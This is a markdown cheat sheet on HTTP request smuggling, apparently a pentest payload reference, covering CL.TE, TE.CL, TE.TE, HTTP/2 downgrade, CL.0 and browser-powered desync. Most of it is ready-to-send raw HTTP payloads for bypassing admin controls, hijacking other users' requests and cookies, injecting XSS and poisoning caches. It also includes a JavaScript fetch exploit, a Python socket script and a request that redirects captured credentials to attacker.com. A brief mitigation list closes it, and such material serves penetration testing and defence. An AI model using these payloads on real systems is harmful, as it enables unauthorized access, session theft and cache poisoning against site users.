# HTTP Request Smuggling

## Summary

HTTP Request Smuggling exploits discrepancies in how front-end (reverse proxy, CDN, load balancer) and back-end servers parse HTTP request boundaries. When these components disagree on where one request ends and another begins, an attacker can "smuggle" a crafted request that the front-end sees as part of one request but the back-end interprets as a separate, attacker-controlled request.

This leads to:
- Bypassing security controls (WAFs, ACLs, authentication)
- Poisoning web caches
- Hijacking other users' requests
- Delivering reflected XSS without user interaction
- Credential theft and session hijacking

## Tools

| Tool | Description |
|------|-------------|
| [smuggler.py](https://github.com/defparam/smuggler) | Automated HTTP request smuggling detection |
| [h2csmuggler](https://github.com/BishopFox/h2cSmuggler) | HTTP/2 cleartext smuggling tool |
| [http-request-smuggler](https://github.com/PortSwigger/http-request-smuggler) | Burp Suite extension for smuggling |
| [request_smuggler](https://github.com/Sh1Yo/request_smuggler) | Rust-based smuggling tool |
| Burp Suite Repeater | Manual crafting with `\r\n` control |
| [smuggler-py](https://github.com/gwen001/pentest-tools/blob/master/smuggler.py) | Simple CL.TE / TE.CL scanner |

## Core Concepts

### How HTTP Delimits Requests

Two mechanisms determine request length:

1. **Content-Length (CL):** `Content-Length: 13` — body is exactly 13 bytes
2. **Transfer-Encoding (TE):** `Transfer-Encoding: chunked` — body sent in chunks, terminated by `0\r\n\r\n`

**RFC 7230** states: if both headers are present, Transfer-Encoding takes precedence. But not all servers implement this correctly.

### Smuggling Variants

| Variant | Front-End Uses | Back-End Uses |
|---------|---------------|---------------|
| CL.TE | Content-Length | Transfer-Encoding |
| TE.CL | Transfer-Encoding | Content-Length |
| TE.TE | Transfer-Encoding | Transfer-Encoding (obfuscation) |
| H2.CL | HTTP/2 | Content-Length (downgraded) |
| H2.TE | HTTP/2 | Transfer-Encoding (downgraded) |
| CL.0 | Content-Length | Ignores body entirely |

---

## CL.TE Smuggling

The front-end uses Content-Length, the back-end uses Transfer-Encoding.

### Basic CL.TE

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

The front-end forwards 13 bytes (up to `SMUGGLED`). The back-end processes chunked encoding, sees `0\r\n\r\n` as the end, and treats `SMUGGLED` as the start of the next request.

### CL.TE to Bypass Front-End Controls

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

### CL.TE Request Hijacking

Capture another user's request by smuggling a request with a long Content-Length that absorbs the next user's request:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 256
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 800
Cookie: session=attacker_session

comment=
```

The next legitimate user's request (including their cookies) gets appended to `comment=` and posted as a comment visible to the attacker.

---

## TE.CL Smuggling

The front-end uses Transfer-Encoding, the back-end uses Content-Length.

### Basic TE.CL

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```

The front-end sees chunked encoding, processes chunks `8\r\nSMUGGLED\r\n0\r\n\r\n`. The back-end reads only 3 bytes (`8\r\n`), leaving `SMUGGLED\r\n0\r\n\r\n` as the start of the next request.

### TE.CL to Bypass Front-End Controls

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

71
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
0


```

### TE.CL to Deliver XSS

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

A2
GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(document.cookie)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
0


```

---

## TE.TE Smuggling (Obfuscation)

Both servers support Transfer-Encoding, but one can be tricked into not processing it via obfuscation.

### TE Header Obfuscation Techniques

```http
Transfer-Encoding: xchunked

Transfer-Encoding : chunked

Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding:[tab]chunked

GET / HTTP/1.1
 Transfer-Encoding: chunked

X: X[\n]Transfer-Encoding: chunked

Transfer-Encoding
 : chunked

Transfer-Encoding: chunk
```

### TE.TE Example (Front-End Ignores Obfuscated TE)

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked
Transfer-encoding: x

71
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
0


```

---

## HTTP/2 Downgrade Smuggling

When front-ends accept HTTP/2 but translate to HTTP/1.1 for the back-end, smuggling via HTTP/2 pseudo-headers and body manipulation becomes possible.

### H2.CL Smuggling

HTTP/2 has its own framing and doesn't use Content-Length for delimiting, but the front-end may add a CL header during downgrade:

```
:method: POST
:path: /
:authority: vulnerable-website.com
content-type: application/x-www-form-urlencoded
content-length: 0

GET /admin HTTP/1.1
Host: vulnerable-website.com

```

The HTTP/2 frame carries the full body. The front-end downgrades it, setting `Content-Length: 0`. The back-end sees an empty POST followed by a smuggled GET.

### H2.TE Smuggling

Inject Transfer-Encoding in HTTP/2 (normally forbidden, but some front-ends allow it):

```
:method: POST
:path: /
:authority: vulnerable-website.com
content-type: application/x-www-form-urlencoded
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable-website.com

```

### HTTP/2 Header Injection via CRLF

HTTP/2 binary framing doesn't use `\r\n` delimiters, but if the front-end doesn't sanitize during downgrade:

```
:method: GET
:path: /
:authority: vulnerable-website.com
header: value\r\nTransfer-Encoding: chunked\r\n
```

After downgrade, this injects the TE header into the HTTP/1.1 request.

### HTTP/2 Request Splitting

```
:method: GET
:path: /
:authority: vulnerable-website.com
header: value\r\n\r\nGET /admin HTTP/1.1\r\nHost: vulnerable-website.com
```

---

## CL.0 Desync

The back-end ignores the request body entirely, regardless of Content-Length.

### Detection

```http
POST /likely-static-resource HTTP/1.1
Host: vulnerable-website.com
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

GET /hopefully404 HTTP/1.1
Foo: x
```

If you receive a 404 for `/hopefully404` on a follow-up normal request, the back-end ignored the body of the POST and treated it as a new request.

### Common CL.0 Targets

- Static file endpoints (`/images/`, `/static/`, `/assets/`)
- Server-level redirects (`/` → `/en/`)
- Endpoints on specific back-end servers behind load balancing

---

## Browser-Powered Smuggling

### Client-Side Desync (CSD)

Exploits browsers' connection reuse. If a server keeps a connection alive but misinterprets the request length:

```javascript
fetch('https://vulnerable-website.com/', {
    method: 'POST',
    body: "GET /admin HTTP/1.1\r\nHost: vulnerable-website.com\r\n\r\n",
    mode: 'cors',
    credentials: 'include',
    headers: {
        'Content-Type': 'text/plain'
    }
}).catch(() => {
    // Connection is now poisoned
    fetch('https://vulnerable-website.com/').then(r => r.text()).then(console.log);
});
```

### Pause-Based Desync

Send headers with a CL, then pause. If the front-end forwards before the body arrives and the back-end times out waiting:

```python
import socket, time

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(('vulnerable-website.com', 443))
# Wrap in SSL as needed

request = (
    b"POST / HTTP/1.1\r\n"
    b"Host: vulnerable-website.com\r\n"
    b"Content-Length: 100\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"\r\n"
)
sock.send(request)
time.sleep(61)  # Exceed back-end timeout
sock.send(b"GET /admin HTTP/1.1\r\nHost: vulnerable-website.com\r\n\r\n")
print(sock.recv(4096))
```

---

## Cache Poisoning via Smuggling

Smuggle a request that returns attacker-controlled content, which then gets cached by the front-end for a popular URL:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 130
Transfer-Encoding: chunked

0

GET /static/popular.js HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=1
```

If the smuggled request causes a redirect or error page containing attacker input, and the cache keys on the URL path, subsequent users receive the poisoned response for `/static/popular.js`.

### Cache Poisoning + XSS

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 178
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

If `/post/next?postId=3` returns a 302 redirect and the redirect URL is cacheable, the response for the smuggled request gets cached.

---

## Detection Techniques

### Timing-Based Detection

**CL.TE Detection:**
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```
If vulnerable: the back-end waits for the next chunk (timeout = delay detected).

**TE.CL Detection:**
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```
If vulnerable: the back-end reads 6 bytes and processes normally, but `X` poisons the next request.

### Differential Response Detection

Send two requests on the same connection:

1. The smuggling probe
2. A normal request to a known endpoint

If the response to request 2 is unexpected (404, different content, different host), smuggling occurred.

### Automated Detection with smuggler.py

```bash
# Basic scan
python3 smuggler.py -u https://target.com/

# With specific methods
python3 smuggler.py -u https://target.com/ -m POST

# Scan list of URLs
python3 smuggler.py -l urls.txt

# Verbose output
python3 smuggler.py -u https://target.com/ -v 3
```

### Burp Suite Detection

```
1. Send request to Repeater
2. Disable "Update Content-Length"
3. Add both CL and TE headers
4. Modify body with smuggled request
5. Send and observe response timing / content
```

---

## Exploitation Scenarios

### Bypass IP-Based Access Controls

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 54
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: 127.0.0.1
X-Forwarded-For: 127.0.0.1

```

### Steal Credentials via Open Redirect

```http
POST /login HTTP/1.1
Host: vulnerable-website.com
Content-Length: 160
Transfer-Encoding: chunked

0

GET /redirect?url=https://attacker.com/steal HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 500

stolen=
```

### Web Socket Smuggling

```http
GET /chat HTTP/1.1
Host: vulnerable-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Connection: Upgrade, keep-alive
Upgrade: websocket

GET /admin HTTP/1.1
Host: vulnerable-website.com

```

If the front-end sees the upgrade but the back-end doesn't support WebSocket, the connection falls through and the smuggled request executes.

---

## Mitigation and Defense

- Use HTTP/2 end-to-end (don't downgrade)
- Normalize ambiguous requests at the front-end
- Reject requests with both CL and TE
- Reject requests with malformed TE values
- Close back-end connections after each request (disable keep-alive)
- Use same HTTP parsing library across all tiers

## References

- [PortSwigger - HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger - HTTP/2 Request Smuggling](https://portswigger.net/web-security/request-smuggling/advanced)
- [PortSwigger - Browser-Powered Smuggling](https://portswigger.net/web-security/request-smuggling/browser)
- [James Kettle - HTTP Desync Attacks](https://portswigger.net/research/http-desync-attacks)
- [James Kettle - HTTP/2: The Sequel is Always Worse](https://portswigger.net/research/http2)
- [Albinowax - Client-Side Desync](https://portswigger.net/research/browser-powered-desync-attacks)
- [PayloadsAllTheThings - Request Smuggling](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Request%20Smuggling)
- [RFC 7230 Section 3.3.3](https://tools.ietf.org/html/rfc7230#section-3.3.3)
